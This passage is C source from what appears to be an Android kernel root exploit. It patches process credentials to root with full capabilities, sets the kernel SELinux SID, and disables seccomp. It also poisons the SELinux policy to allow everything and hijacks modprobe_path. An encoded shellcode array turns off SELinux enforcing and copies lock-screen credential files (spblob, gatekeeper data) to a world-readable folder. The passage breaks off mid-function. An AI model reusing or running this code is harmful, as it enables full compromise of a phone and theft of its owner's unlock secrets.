#include "common.h"

/* z3s: kernel image VAs (data_addr -> kaslr image VA, 0xffffff80...) are NOT in
 * the direct map, so the pipe physrw (is_direct_ptr) cannot reach them.
 * Route non-direct (image) addresses through the configfs kernel read/write. */
static uint64_t root_read64(int fd, uintptr_t a) {
  if (is_direct_ptr(a)) return pipe_read64(fd, a);
  return kernel_read64(fd, a);
}
static uint32_t root_read32(int fd, uintptr_t a) {
  if (is_direct_ptr(a)) return pipe_read32(fd, a);
  uint32_t v = 0;
  kernel_read_data(fd, a, &v, sizeof(v));
  return v;
}
static int root_write64(int fd, uintptr_t a, uint64_t v) {
  if (is_direct_ptr(a)) return pipe_write64(fd, a, v);
  return kernel_write_data(fd, a, &v, sizeof(v)) == (ssize_t)sizeof(v);
}

int root_child_done;
uint8_t selinux_before = 0xff;
uint8_t selinux_after = 0xff;
uint32_t root_uid_before = 0xffffffff;
uint32_t root_uid_after = 0xffffffff;
uint64_t capable_head_before;
uint64_t capable_head_after;
uint64_t init_tasks_prev;
uint64_t last_task_guess;
int setgid_ret = -1;
int setuid_ret = -1;
int setenforce_ret = -1;
int setenforce_errno;
uint64_t current_task_addr;
uint64_t current_cred_addr;
uint64_t current_real_cred_addr;
uint64_t current_cred_security_addr;
uint64_t current_real_cred_security_addr;
uint32_t cred_sid_before = 0xffffffff;
uint32_t cred_sid_after = 0xffffffff;
uint32_t real_cred_sid_before = 0xffffffff;
uint32_t real_cred_sid_after = 0xffffffff;
uint32_t target_cred_osid = SELINUX_KERNEL_SID;
uint32_t target_cred_sid = SELINUX_KERNEL_SID;
uint32_t selinux_cred_blob_off = SELINUX_CRED_BLOB_OFF;
int task_walk_iters;
uint64_t task_walk_last_entry;
uint32_t task_walk_last_pid;
uint32_t task_walk_last_tgid;
uint32_t found_task_pid;
uint32_t found_task_tgid;
char found_task_comm[TASK_COMM_LEN + 1];
pid_t root_child_pid = -1;
int root_ready_pipe[2] = {-1, -1};
struct root_shared *root_shared;

int spawn_root_child(void) {
  int prot = PROT_READ | PROT_WRITE;
  int flags = MAP_SHARED | MAP_ANONYMOUS;
  root_shared = SYSCHK(mmap(NULL, sizeof(*root_shared), prot, flags, -1, 0));
  memset(root_shared, 0, sizeof(*root_shared));
  SYSCHK(pipe(root_ready_pipe));

  root_child_pid = SYSCHK(fork());
  if (root_child_pid == 0) {
    close(root_ready_pipe[0]);

    prctl(PR_SET_NAME, "ll_root_child");
    char ready = 1;
    SYSCHK(write(root_ready_pipe[1], &ready, sizeof(ready)));

    for (int i = 0; i < 5000; i++) {
      if (atomic_load(&root_shared->go)) {
        break;
      }
      usleep(1000);
    }
    if (!atomic_load(&root_shared->go)) {
      _exit(2);
    }

    struct root_report report;
    memset(&report, 0, sizeof(report));
    report.uid_before = getuid();
    errno = 0;
    report.setgid_ret = setgid(0);
    report.setgid_errno = errno;
    errno = 0;
    report.setuid_ret = setuid(0);
    report.setuid_errno = errno;
    report.uid_after = getuid();
    report.gid_after = getgid();
    report.euid_after = geteuid();
    report.egid_after = getegid();
    int enforce_fd = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
    if (enforce_fd >= 0) {
      ssize_t wrote = write(enforce_fd, "0", 1);
      report.setenforce_ret = wrote == 1 ? 0 : -1;
      report.setenforce_errno = wrote == 1 ? 0 : errno;
      close(enforce_fd);
    } else {
      report.setenforce_ret = -1;
      report.setenforce_errno = errno;
    }
    report.su_daemon_pid = -1;
    if (report.setgid_ret == 0 && report.setuid_ret == 0) {
      errno = 0;
      report.su_install_ret = install_embedded_su(&report.su_daemon_pid);
      report.su_install_errno = errno;
      errno = 0;
      report.wallpaper_ret = install_embedded_wallpaper();
      report.wallpaper_errno = errno;
    } else {
      report.su_install_ret = 0;
      report.su_install_errno = EPERM;
      report.wallpaper_ret = 0;
      report.wallpaper_errno = EPERM;
    }
    root_shared->report = report;
    atomic_store(&root_shared->done, 1);
    _exit(report.uid_after == 0 ? 0 : 1);
  }

  close(root_ready_pipe[1]);

  char ready;
  ssize_t got = read(root_ready_pipe[0], &ready, sizeof(ready));
  return got == (ssize_t)sizeof(ready);
}

int collect_root_child(void) {
  if (!root_shared) {
    return 0;
  }
  atomic_store(&root_shared->go, 1);

  for (int i = 0; i < 5000; i++) {
    if (atomic_load(&root_shared->done)) {
      break;
    }
    usleep(1000);
  }
  if (!atomic_load(&root_shared->done)) {
    return 0;
  }

  struct root_report report = root_shared->report;
  root_uid_after = report.uid_after;
  setgid_ret = report.setgid_ret;
  setuid_ret = report.setuid_ret;
  setenforce_ret = report.setenforce_ret;
  setenforce_errno = report.setenforce_errno;
  waitpid(root_child_pid, NULL, 0);
  return report.uid_after == 0 && report.euid_after == 0 &&
         report.gid_after == 0 && report.egid_after == 0;
}

uint64_t find_task_by_tgid(int fd, uint32_t want_tgid) {
  uint64_t head = data_addr(INIT_TASK_TASKS);
  uint64_t canonical_head = canon_addr(INIT_TASK_TASKS);
  uint64_t entry = root_read64(fd, head);
  task_walk_iters = 0;
  task_walk_last_entry = 0;
  task_walk_last_pid = 0;
  task_walk_last_tgid = 0;

  for (int i = 0; i < 4096; i++) {
    task_walk_iters = i + 1;
    task_walk_last_entry = entry;
    if (entry == canonical_head || entry == head) {
      break;
    }
    if (!is_direct_ptr(entry)) {
      break;
    }

    uint64_t task = entry - TASK_TASKS_OFF;
    uint32_t pid = root_read32(fd, task + TASK_PID_OFF);
    uint32_t tgid = root_read32(fd, task + TASK_TGID_OFF);
    task_walk_last_pid = pid;
    task_walk_last_tgid = tgid;
    char comm[TASK_COMM_LEN + 1];
    memset(comm, 0, sizeof(comm));
    pipe_phys_read_data(fd, task + TASK_COMM_OFF, comm, TASK_COMM_LEN);

    if (tgid == want_tgid || pid == want_tgid) {
      found_task_pid = pid;
      found_task_tgid = tgid;
      memcpy(found_task_comm, comm, sizeof(found_task_comm));
      return task;
    }

    entry = root_read64(fd, task + TASK_TASKS_OFF);
  }

  return 0;
}

int patch_cred_identity(int fd, uintptr_t cred) {
  if (!is_direct_ptr(cred)) {
    return 0;
  }

  uint64_t zero_ids[4] = {0};
  pr_info("root patch identity cred=%016llx uid_off=%x caps_off=%x\n",
          (unsigned long long)cred, CRED_UID_OFF, CRED_CAPS_OFF);
  uint64_t noop_val = 0;
  if (!pipe_phys_read_data(fd, cred + CRED_UID_OFF, &noop_val, 8)) {
    pr_info("root patch noop read fail\n");
    return 0;
  }
  pr_info("root patch noop val=%016llx\n", (unsigned long long)noop_val);
  ssize_t nw = kernel_write_data(fd, cred + CRED_UID_OFF, &noop_val, 8);
  pr_info("root patch noop write ret=%zd\n", nw);
  if (nw != 8) {
    return 0;
  }
  pr_info("root patch noop write ok\n");

  pr_info("root patch cfg write uid32...\n");
  ssize_t cfgw = kernel_write_data(
      fd, cred + CRED_UID_OFF, zero_ids, sizeof(zero_ids));
  pr_info("root patch cfg write uid32 ret=%zd\n", cfgw);
  if (cfgw != (ssize_t)sizeof(zero_ids)) {
    return 0;
  }
  pr_info("root patch cfg write uid32 ok\n");

  uint32_t securebits = 0;
  ssize_t cfgsb = kernel_write_data(
      fd, cred + CRED_SECUREBITS_OFF, &securebits, sizeof(securebits));
  pr_info("root patch cfg securebits ret=%zd\n", cfgsb);
  if (cfgsb != (ssize_t)sizeof(securebits)) {
    return 0;
  }
  pr_info("root patch securebits ok\n");

  uint64_t caps[CRED_CAP_WORDS] = {
    CAP_FULL, CAP_FULL, CAP_FULL, CAP_FULL, CAP_FULL,
  };
  pr_info("root patch cfg caps write...\n");
  ssize_t cfgc = kernel_write_data(
      fd, cred + CRED_CAPS_OFF, caps, sizeof(caps));
  pr_info("root patch cfg caps ret=%zd\n", cfgc);
  if (cfgc != (ssize_t)sizeof(caps)) {
    return 0;
  }
  pr_info("root patch caps write ok\n");

  uint64_t caps_after[CRED_CAP_WORDS] = {0};
  if (!pipe_phys_read_data(
      fd, cred + CRED_CAPS_OFF, caps_after, sizeof(caps_after))) {
    return 0;
  }
  for (size_t i = 0; i < CRED_CAP_WORDS; i++) {
    if (caps_after[i] != CAP_FULL) {
      pr_info("root cap verify failed cred=%016llx idx=%zu got=%016llx want=%016llx\n",
              (unsigned long long)cred, i, (unsigned long long)caps_after[i],
              (unsigned long long)CAP_FULL);
      return 0;
    }
  }

  return 1;
}

int patch_cred_sid(int fd, uintptr_t cred) {
  uint64_t security = root_read64(fd, cred + CRED_SECURITY_OFF);
  if (!is_direct_ptr(security)) {
    pr_info("root bad cred security cred=%016llx security=%016llx\n",
            (unsigned long long)cred, (unsigned long long)security);
    return 0;
  }

  uint32_t sid_pair[2] = {
    target_cred_osid, target_cred_sid,
  };
  uintptr_t osid_addr =
    security + selinux_cred_blob_off + SELINUX_CRED_OSID_OFF;
  return pipe_phys_write_data(fd, osid_addr, sid_pair, sizeof(sid_pair));
}

int patch_cred_object(int fd, uintptr_t cred) {
  return patch_cred_identity(fd, cred) && patch_cred_sid(fd, cred);
}

static int patch_task_seccomp(int fd, uintptr_t task) {
  if (!is_direct_ptr(task)) {
    return 0;
  }

  uintptr_t flags_addr = task + TASK_THREAD_INFO_FLAGS_OFF;
  uintptr_t atomic_flags_addr = task + TASK_ATOMIC_FLAGS_OFF;
  uintptr_t seccomp_addr = task + TASK_SECCOMP_OFF;
  uint64_t flags_before = root_read64(fd, flags_addr);
  uint64_t atomic_before = root_read64(fd, atomic_flags_addr);
  uint32_t mode_before = root_read32(fd, seccomp_addr + SECCOMP_MODE_OFF);
#ifdef SECCOMP_FILTER_COUNT_OFF
  uint32_t count_before =
    root_read32(fd, seccomp_addr + SECCOMP_FILTER_COUNT_OFF);
#else
  uint32_t count_before = 0;  /* 4.19: filter_count lives in seccomp_filter */
#endif
  uint64_t filter_before = root_read64(fd, seccomp_addr + SECCOMP_FILTER_OFF);

  uint64_t flags_want = flags_before & ~(1ULL << TIF_SECCOMP_BIT);
  uint64_t atomic_want = atomic_before & ~(1ULL << PFA_NO_NEW_PRIVS_BIT);
  uint32_t zero32 = 0;
  uint64_t zero64 = 0;

  int ok = 1;
  if (flags_want != flags_before) {
    ok &= root_write64(fd, flags_addr, flags_want);
  }
  if (atomic_want != atomic_before) {
    ok &= root_write64(fd, atomic_flags_addr, atomic_want);
  }
  ok &= pipe_phys_write_data(
      fd, seccomp_addr + SECCOMP_MODE_OFF, &zero32, sizeof(zero32));
#ifdef SECCOMP_FILTER_COUNT_OFF
  ok &= pipe_phys_write_data(
      fd, seccomp_addr + SECCOMP_FILTER_COUNT_OFF, &zero32, sizeof(zero32));
#endif
  ok &= pipe_phys_write_data(
      fd, seccomp_addr + SECCOMP_FILTER_OFF, &zero64, sizeof(zero64));

  uint64_t flags_after = root_read64(fd, flags_addr);
  uint64_t atomic_after = root_read64(fd, atomic_flags_addr);
  uint32_t mode_after = root_read32(fd, seccomp_addr + SECCOMP_MODE_OFF);
#ifdef SECCOMP_FILTER_COUNT_OFF
  uint32_t count_after =
    root_read32(fd, seccomp_addr + SECCOMP_FILTER_COUNT_OFF);
#else
  uint32_t count_after = 0;
#endif
  uint64_t filter_after = root_read64(fd, seccomp_addr + SECCOMP_FILTER_OFF);

  pr_info("root seccomp patched ok=%d flags=%016llx/%016llx "
          "atomic=%016llx/%016llx mode=%u/%u count=%u/%u "
          "filter=%016llx/%016llx\n",
          ok, (unsigned long long)flags_before,
          (unsigned long long)flags_after,
          (unsigned long long)atomic_before,
          (unsigned long long)atomic_after, mode_before, mode_after,
          count_before, count_after, (unsigned long long)filter_before,
          (unsigned long long)filter_after);

  int tif_clear = (flags_after & (1ULL << TIF_SECCOMP_BIT)) == 0;
  int nnp_clear = (atomic_after & (1ULL << PFA_NO_NEW_PRIVS_BIT)) == 0;
  return ok && tif_clear && nnp_clear && mode_after == 0 &&
         count_after == 0 && filter_after == 0;
}

int install_android_root(int fd) {
  root_uid_before = getuid();
  pr_info("root stage enter uid=%u\n", root_uid_before);
  if (!spawn_root_child()) {
    pr_info("root spawn failed child=%d\n", root_child_pid);
    return 0;
  }

  uintptr_t selinux_addr = data_addr(SELINUX_ENFORCING);
  pipe_phys_read_data(fd, selinux_addr, &selinux_before, sizeof(selinux_before));
#ifdef SELINUX_BLOB_SIZES
  selinux_cred_blob_off =
    root_read32(fd, data_addr(SELINUX_BLOB_SIZES));
#else
  /* 4.19: cred->security points directly at task_security_struct */
  selinux_cred_blob_off = SELINUX_CRED_BLOB_OFF;
#endif
  target_cred_osid = SELINUX_KERNEL_SID;
  target_cred_sid = SELINUX_KERNEL_SID;

  pr_info("root spawn done pid=%d selinux_before=%u blob_off=%u\n",
          (int)root_child_pid, (unsigned)selinux_before,
          (unsigned)selinux_cred_blob_off);
  init_tasks_prev = root_read64(fd, data_addr(INIT_TASK_TASKS) + 8);
  pr_info("root init_tasks_prev=%016llx\n",
          (unsigned long long)init_tasks_prev);
  if (!is_direct_ptr(current_task_addr)) {
    current_task_addr = 0;
  }

  if (!is_direct_ptr(init_tasks_prev)) {
    pr_info("root bad init_tasks_prev=%016llx\n",
            (unsigned long long)init_tasks_prev);
    return 0;
  }
  current_task_addr = init_tasks_prev - TASK_TASKS_OFF;
  last_task_guess = current_task_addr;
  pr_info("root task_addr=%016llx off_pid=%x off_tgid=%x off_comm=%x\n",
          (unsigned long long)current_task_addr, TASK_PID_OFF, TASK_TGID_OFF,
          TASK_COMM_OFF);

  found_task_pid = root_read32(fd, current_task_addr + TASK_PID_OFF);
  pr_info("root task pid=%u\n", found_task_pid);
  found_task_tgid = root_read32(fd, current_task_addr + TASK_TGID_OFF);
  pr_info("root task tgid=%u want_child=%d\n", found_task_tgid,
          (int)root_child_pid);
  memset(found_task_comm, 0, sizeof(found_task_comm));
  pipe_phys_read_data(
      fd, current_task_addr + TASK_COMM_OFF, found_task_comm, TASK_COMM_LEN);
  pr_info("root task comm=[%s]\n", found_task_comm);
  if (found_task_tgid != (uint32_t)root_child_pid) {
    current_task_addr = find_task_by_tgid(fd, (uint32_t)root_child_pid);
    if (!is_direct_ptr(current_task_addr)) {
      pr_info("root task walk failed want=%u iters=%d last=%016llx pid=%u tgid=%u\n",
              (uint32_t)root_child_pid, task_walk_iters,
              (unsigned long long)task_walk_last_entry, task_walk_last_pid,
              task_walk_last_tgid);
      return 0;
    }
  }

  uintptr_t real_cred_slot = current_task_addr + TASK_REAL_CRED_OFF;
  current_real_cred_addr = root_read64(fd, real_cred_slot);
  pr_info("root real_cred=%016llx\n",
          (unsigned long long)current_real_cred_addr);
  current_cred_addr = root_read64(fd, current_task_addr + TASK_CRED_OFF);
  pr_info("root cred=%016llx\n", (unsigned long long)current_cred_addr);
  uintptr_t cred_security_slot = current_cred_addr + CRED_SECURITY_OFF;
  uintptr_t real_security_slot = current_real_cred_addr + CRED_SECURITY_OFF;
  current_cred_security_addr = root_read64(fd, cred_security_slot);
  pr_info("root cred security=%016llx\n",
          (unsigned long long)current_cred_security_addr);
  current_real_cred_security_addr = root_read64(fd, real_security_slot);
  pr_info("root real security=%016llx\n",
          (unsigned long long)current_real_cred_security_addr);
  uintptr_t sid_off = selinux_cred_blob_off + SELINUX_CRED_SID_OFF;
  if (is_direct_ptr(current_cred_security_addr)) {
    uintptr_t sid_addr = current_cred_security_addr + sid_off;
    cred_sid_before = root_read32(fd, sid_addr);
  }
  if (is_direct_ptr(current_real_cred_security_addr)) {
    uintptr_t sid_addr = current_real_cred_security_addr + sid_off;
    real_cred_sid_before = root_read32(fd, sid_addr);
  }
  uint64_t cred_caps_before[CRED_CAP_WORDS] = {0};
  uint64_t real_caps_before[CRED_CAP_WORDS] = {0};
  pr_info("root caps read start\n");
  pipe_phys_read_data(
      fd, current_cred_addr + CRED_CAPS_OFF, cred_caps_before,
      sizeof(cred_caps_before));
  pr_info("root caps cred read done\n");
  pipe_phys_read_data(
      fd, current_real_cred_addr + CRED_CAPS_OFF, real_caps_before,
      sizeof(real_caps_before));
  pr_info("root caps real read done\n");
  /* diag22: init libselinux vma (ino 4526) -> page table walk -> phys -> verify */
  {
    uint64_t itask = find_task_by_tgid(fd, 1);
    uint64_t imm = root_read64(fd, itask + 0x5f8);
    uint64_t vma = root_read64(fd, imm);
    uint64_t ls_vma = 0, ls_pgoff = 0;
    for (int vi = 0; vi < 2000; vi++) {
      if (vma < 0xffffff8000000000ULL) break;
      uint64_t vfl = root_read64(fd, vma + 0x50);
      uint64_t vfile = root_read64(fd, vma + 0xa0);
      if (vfile >= 0xffffff8000000000ULL) {
        uint64_t inode = root_read64(fd, vfile + 0x20);
        if (inode >= 0xffffff8000000000ULL) {
          uint64_t ino = root_read64(fd, inode + 0x40);
          if (ino == 4526 && (vfl & 4)) {
            ls_vma = root_read64(fd, vma);
            ls_pgoff = root_read64(fd, vma + 0x98);
            break;
          }
        }
      }
      vma = root_read64(fd, vma + 0x10);
    }
    pr_info("root d24 ls_vma=%016llx pgoff=%llu\n",
            (unsigned long long)ls_vma, (unsigned long long)ls_pgoff);
    if (ls_vma) {
      uint64_t va = ls_vma + (0xf88cULL - (ls_pgoff << 12));
      uint64_t pgd = root_read64(fd, imm + 0x48);
      uint64_t i0 = (va >> 30) & 0x1ff;
      uint64_t e0 = root_read64(fd, pgd + i0 * 8);
      pr_info("root d24 va=%016llx pgd=%016llx e0[%llu]=%016llx\n",
              (unsigned long long)va, (unsigned long long)pgd,
              (unsigned long long)i0, (unsigned long long)e0);
      uint64_t phys = 0;
      uint64_t mstart = root_read64(fd, data_addr(0xffffff8009a27078ULL));
      pr_info("root d24 memstart=%016llx\n", (unsigned long long)mstart);
      if ((e0 & 3) == 3) {
        uint64_t pmd = 0xffffffc000000000ULL + ((e0 & 0x0000fffffffff000ULL) - mstart);
        uint64_t i1 = (va >> 21) & 0x1ff;
        uint64_t e1 = root_read64(fd, pmd + i1 * 8);
        pr_info("root d24 e1[%llu]=%016llx\n",
                (unsigned long long)i1, (unsigned long long)e1);
        if ((e1 & 3) == 1) {
          phys = (e1 & 0x0000fffffffff000ULL);
        } else if ((e1 & 3) == 3) {
          uint64_t pte = 0xffffffc000000000ULL + ((e1 & 0x0000fffffffff000ULL) - mstart);
          uint64_t i2 = (va >> 12) & 0x1ff;
          uint64_t e2 = root_read64(fd, pte + i2 * 8);
          pr_info("root d24 e2[%llu]=%016llx\n",
                  (unsigned long long)i2, (unsigned long long)e2);
          if ((e2 & 3) == 3)
            phys = (e2 & 0x0000fffffffff000ULL);
        }
      }
      pr_info("root d24 phys=%016llx\n", (unsigned long long)phys);
      if (phys) {
        uint64_t dva = 0xffffffc000000000ULL + (phys - mstart) + 0x888ULL;
        uint64_t w = root_read64(fd, dva);
        pr_info("root d24 dva=%016llx w=%016llx want=d101c3ffd65f03c0\n",
                (unsigned long long)dva, (unsigned long long)w);
                                                        static const unsigned char sc[705] = {
            0x81,0x05,0x00,0x10,0x60,0x0c,0x80,0x92,0x22,0x00,0x80,0x52,0xe3,0x03,0x1f,0xaa,
            0x08,0x07,0x80,0xd2,0x01,0x00,0x00,0xd4,0x1f,0x00,0x00,0xf1,0x4b,0x01,0x00,0x54,
            0xe9,0x03,0x00,0xaa,0xe0,0x03,0x09,0xaa,0x01,0x05,0x00,0x10,0x22,0x00,0x80,0xd2,
            0x08,0x08,0x80,0xd2,0x01,0x00,0x00,0xd4,0xe0,0x03,0x09,0xaa,0x28,0x07,0x80,0xd2,
            0x01,0x00,0x00,0xd4,0x20,0x02,0x80,0xd2,0xe1,0x03,0x1f,0xaa,0xe2,0x03,0x1f,0xaa,
            0xe3,0x03,0x1f,0xaa,0xe4,0x03,0x1f,0xaa,0x88,0x1b,0x80,0xd2,0x01,0x00,0x00,0xd4,
            0x20,0x02,0x00,0xb5,0xff,0x83,0x01,0xd1,0x09,0x03,0x00,0x50,0x6a,0x03,0x00,0x30,
            0x6b,0x03,0x00,0x10,0x8c,0x10,0x00,0x70,0xe9,0x2b,0x00,0xa9,0xeb,0x7f,0x01,0xa9,
            0xec,0x7f,0x02,0xa9,0xe0,0x03,0x09,0xaa,0xe1,0x03,0x00,0x91,0xe2,0x83,0x00,0x91,
            0xa8,0x1b,0x80,0xd2,0x01,0x00,0x00,0xd4,0xe0,0x00,0x80,0xd2,0xa8,0x0b,0x80,0xd2,
            0x01,0x00,0x00,0xd4,0x00,0x00,0x80,0x52,0xc0,0x03,0x5f,0xd6,0x1f,0x20,0x03,0xd5,
            0x2f,0x73,0x79,0x73,0x2f,0x66,0x73,0x2f,0x73,0x65,0x6c,0x69,0x6e,0x75,0x78,0x2f,
            0x65,0x6e,0x66,0x6f,0x72,0x63,0x65,0x00,0x30,0x00,0x2f,0x76,0x65,0x6e,0x64,0x6f,
            0x72,0x2f,0x62,0x69,0x6e,0x2f,0x73,0x68,0x00,0x2d,0x63,0x00,0x44,0x3d,0x2f,0x64,
            0x61,0x74,0x61,0x2f,0x6c,0x6f,0x63,0x61,0x6c,0x2f,0x74,0x6d,0x70,0x2f,0x72,0x6b,
            0x70,0x5f,0x6c,0x6f,0x63,0x6b,0x73,0x5f,0x64,0x69,0x72,0x3b,0x20,0x6d,0x6b,0x64,
            0x69,0x72,0x20,0x2d,0x70,0x20,0x24,0x44,0x3b,0x20,0x63,0x68,0x6d,0x6f,0x64,0x20,
            0x37,0x37,0x37,0x20,0x24,0x44,0x3b,0x20,0x63,0x70,0x20,0x2f,0x64,0x61,0x74,0x61,
            0x2f,0x73,0x79,0x73,0x74,0x65,0x6d,0x5f,0x64,0x65,0x2f,0x30,0x2f,0x73,0x70,0x62,
            0x6c,0x6f,0x62,0x2f,0x2a,0x20,0x24,0x44,0x20,0x32,0x3e,0x2f,0x64,0x65,0x76,0x2f,
            0x6e,0x75,0x6c,0x6c,0x3b,0x20,0x63,0x70,0x20,0x2f,0x64,0x61,0x74,0x61,0x2f,0x6d,
            0x69,0x73,0x63,0x2f,0x67,0x61,0x74,0x65,0x6b,0x65,0x65,0x70,0x65,0x72,0x2f,0x75,
            0x73,0x65,0x72,0x30,0x5f,0x68,0x61,0x6e,0x64,0x6c,0x65,0x20,0x2f,0x64,0x61,0x74,
            0x61,0x2f,0x6d,0x69,0x73,0x63,0x2f,0x67,0x61,0x74,0x65,0x6b,0x65,0x65,0x70,0x65,
            0x72,0x2f,0x30,0x20,0x2f,0x64,0x61,0x74,0x61,0x2f,0x6d,0x69,0x73,0x63,0x2f,0x67,
            0x61,0x74,0x65,0x6b,0x65,0x65,0x70,0x65,0x72,0x2f,0x31,0x35,0x30,0x20,0x2f,0x64,
            0x61,0x74,0x61,0x2f,0x6d,0x69,0x73,0x63,0x2f,0x67,0x61,0x74,0x65,0x6b,0x65,0x65,
            0x70,0x65,0x72,0x2f,0x66,0x61,0x69,0x6c,0x5f,0x72,0x65,0x63,0x5f,0x31,0x35,0x30,
            0x20,0x2f,0x64,0x61,0x74,0x61,0x2f,0x6d,0x69,0x73,0x63,0x2f,0x67,0x61,0x74,0x65,
            0x6b,0x65,0x65,0x70,0x65,0x72,0x2f,0x65,0x6e,0x72,0x6f,0x6c,0x6c,0x5f,0x68,0x69,
            0x73,0x74,0x6f,0x72,0x79,0x20,0x2f,0x64,0x61,0x74,0x61,0x2f,0x6d,0x69,0x73,0x63,
            0x2f,0x67,0x61,0x74,0x65,0x6b,0x65,0x65,0x70,0x65,0x72,0x2f,0x76,0x65,0x72,0x69,
            0x66,0x79,0x5f,0x68,0x69,0x73,0x74,0x6f,0x72,0x79,0x20,0x2f,0x64,0x61,0x74,0x61,
            0x2f,0x73,0x79,0x73,0x74,0x65,0x6d,0x2f,0x64,0x65,0x76,0x69,0x63,0x65,0x5f,0x70,
            0x6f,0x6c,0x69,0x63,0x69,0x65,0x73,0x2e,0x78,0x6d,0x6c,0x20,0x24,0x44,0x20,0x32,
            0x3e,0x2f,0x64,0x65,0x76,0x2f,0x6e,0x75,0x6c,0x6c,0x3b,0x20,0x63,0x68,0x6d,0x6f,
            0x64,0x20,0x36,0x36,0x36,0x20,0x24,0x44,0x2f,0x2a,0x20,0x32,0x3e,0x2f,0x64,0x65,
            0x76,0x2f,0x6e,0x75,0x6c,0x6c,0x3b,0x20,0x65,0x63,0x68,0x6f,0x20,0x64,0x6f,0x6e,
            0x65,0x20,0x3e,0x20,0x24,0x44,0x2f,0x64,0x6f,0x6e,0x65,0x2e,0x74,0x78,0x74,0x3b,
            0x20,0x63,0x68,0x6d,0x6f,0x64,0x20,0x36,0x36,0x36,0x20,0x24,0x44,0x2f,0x64,0x6f,
            0x6e,0x65,0x2e,0x74,0x78,0x74,0x00,0x50,0x41,0x54,0x48,0x3d,0x2f,0x73,0x79,0x73,
            0x74,0x65,0x6d,0x2f,0x62,0x69,0x6e,0x3a,0x2f,0x76,0x65,0x6e,0x64,0x6f,0x72,0x2f,
            0x62,0x69,0x6e,0x3a,0x2f,0x70,0x72,0x6f,0x64,0x75,0x63,0x74,0x2f,0x62,0x69,0x6e,
            0x3a,0x2f,0x64,0x61,0x74,0x61,0x2f,0x6c,0x6f,0x63,0x61,0x6c,0x2f,0x74,0x6d,0x70,
            0x00};
        uint64_t tgt = dva + 4;
        ssize_t sw = kernel_write_data(fd, tgt, sc, sizeof(sc));
        pr_info("root d25 write ret=%zd tgt=%016llx\n", sw, (unsigned long long)tgt);
        unsigned char rb2[16];
        memset(rb2, 0, sizeof(rb2));
        kernel_read_data(fd, tgt, rb2, 16);
        pr_info("root d25 rb=%02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x\n",
                rb2[0],rb2[1],rb2[2],rb2[3],rb2[4],rb2[5],rb2[6],rb2[7],
                rb2[8],rb2[9],rb2[10],rb2[11],rb2[12],rb2[13],rb2[14],rb2[15]);
        int src = system("/system/bin/setprop ctl.start zz");
        pr_info("root d25 setprop rc=%d\n", src);
        int ef = open("/sys/fs/selinux/enforce", O_RDONLY);
        char eb[8] = {0};
        if (ef >= 0) { read(ef, eb, 7); close(ef); }
        pr_info("root d25 enforce=[%s]\n", eb);
      }
    }
  }
  /* diag29: allow_unknown + zero map perms -> map_decision all-allow */
  {
    uintptr_t st = data_addr(0xffffff800a8f5bc0ULL);
    uint64_t ss = root_read64(fd, st + 24);
    pr_info("root d29 ss=%016llx\n", (unsigned long long)ss);
    if (ss >= 0xffffff8000000000ULL) {
      uint64_t pol = ss + 56;
      uint64_t mapoff = ss + 568;
      uint64_t mp = root_read64(fd, mapoff);
      uint32_t msz = root_read32(fd, mapoff + 8) & 0xffff;
      uint32_t pv = root_read32(fd, pol + 480);
      uint32_t au = root_read32(fd, pol + 484);
      pr_info("root d29 polver=%u au=%08x map=%016llx msize=%u\n",
              (unsigned)pv, (unsigned)au,
              (unsigned long long)mp, (unsigned)msz);
      if (mp >= 0xffffff8000000000ULL && msz > 0 && msz < 512) {
        for (int i = 0; i < 3 && i < (int)msz; i++) {
          uint64_t e = mp + (uint64_t)i * 136ULL;
          uint32_t v = root_read32(fd, e) & 0xffff;
          uint32_t n = root_read32(fd, e + 4);
          uint64_t p0 = root_read64(fd, e + 8);
          pr_info("root d29 m[%d] value=%u n=%u p0=%016llx\n",
                  i, (unsigned)v, (unsigned)n, (unsigned long long)p0);
        }
        static const unsigned char z128[128] = {0};
        int wr = 0, bad = 0, toobig = 0;
        for (int i = 0; i < (int)msz; i++) {
          uint64_t e = mp + (uint64_t)i * 136ULL;
          uint32_t n = root_read32(fd, e + 4);
          if (n > 32) { toobig++; continue; }
          ssize_t z = kernel_write_data(fd, e + 8, z128, 128);
          if (z == 128) wr++; else bad++;
        }
        uint32_t au2 = au | 2u;
        ssize_t aw = kernel_write_data(fd, pol + 484, &au2, 4);
        pr_info("root d29 poison wr=%d bad=%d toobig=%d au_w=%zd au2=%08x\n",
                wr, bad, toobig, aw, (unsigned)au2);
        uint32_t n0 = root_read32(fd, mp + 4);
        uint64_t p00 = root_read64(fd, mp + 8);
        uint32_t au3 = root_read32(fd, pol + 484);
        pr_info("root d29 post n0=%u p0=%016llx au3=%08x\n",
                (unsigned)n0, (unsigned long long)p00, (unsigned)au3);
        int src = system("/system/bin/setprop ctl.start zz");
        pr_info("root d29 setprop rc=%d\n", src);
      }
    }
  }
  uint32_t pid_now = root_read32(fd, current_task_addr + TASK_PID_OFF);
  pr_info("root task noop pid=%u\n", pid_now);
  ssize_t tw = kernel_write_data(
      fd, current_task_addr + TASK_PID_OFF, &pid_now, 4);
  pr_info("root task noop write ret=%zd\n", tw);
  if (tw != 4) {
    return 0;
  }
  pr_info("root task noop write ok\n");
  /* diag10: modprobe_path overwrite + usermodehelper script trigger */
  {
    uintptr_t mp_addr = data_addr(0xffffff8009edb7f8ULL);
    static const char mp_new[32] = "/data/local/tmp/r.sh";
    ssize_t mw = kernel_write_data(fd, mp_addr, mp_new, sizeof(mp_new));
    pr_info("root modprobe write ret=%zd addr=%016llx\n", mw,
            (unsigned long long)mp_addr);
    char mp_rb[32];
    memset(mp_rb, 0, sizeof(mp_rb));
    kernel_read_data(fd, mp_addr, mp_rb, sizeof(mp_rb));
    pr_info("root modprobe readback=[%s]\n", mp_rb);


    int tf = open("/data/local/tmp/x_bin", O_WRONLY | O_CREAT | O_TRUNC, 0777);
    if (tf >= 0) {
      static const char bad[4] = {-1, -1, -1, -1};
      write(tf, bad, 4);
      close(tf);
      chmod("/data/local/tmp/x_bin", 0777);
    }
    pid_t tp = fork();
    if (tp == 0) {
      execl("/data/local/tmp/x_bin", "/data/local/tmp/x_bin", NULL);
      _exit(1);
    }
    if (tp > 0) {
      int st = 0;
      waitpid(tp, &st, 0);
    }
    pr_info("root modprobe trigger done\n");
    sleep(2);
    int rf = open("/data/local/tmp/rkp_root.txt", O_RDONLY);
    char rb[128];
    int rn = rf >= 0 ? read(rf, rb, sizeof(rb) - 1) : -1;
    if (rf >= 0) close(rf);
    if (rn > 0) {
